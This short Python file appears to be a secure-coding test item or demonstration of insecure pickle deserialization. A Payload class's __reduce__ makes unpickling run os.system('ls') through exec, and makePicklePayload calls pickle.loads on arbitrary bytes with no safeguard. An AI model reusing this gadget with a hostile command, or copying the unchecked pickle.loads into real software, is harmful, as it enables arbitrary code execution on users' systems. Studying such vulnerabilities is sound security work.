import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)


def makePicklePayload(data: bytes):
    '''
    Get serialized data from the payload object and deserialize it before returning it
    '''
    return pickle.loads(data)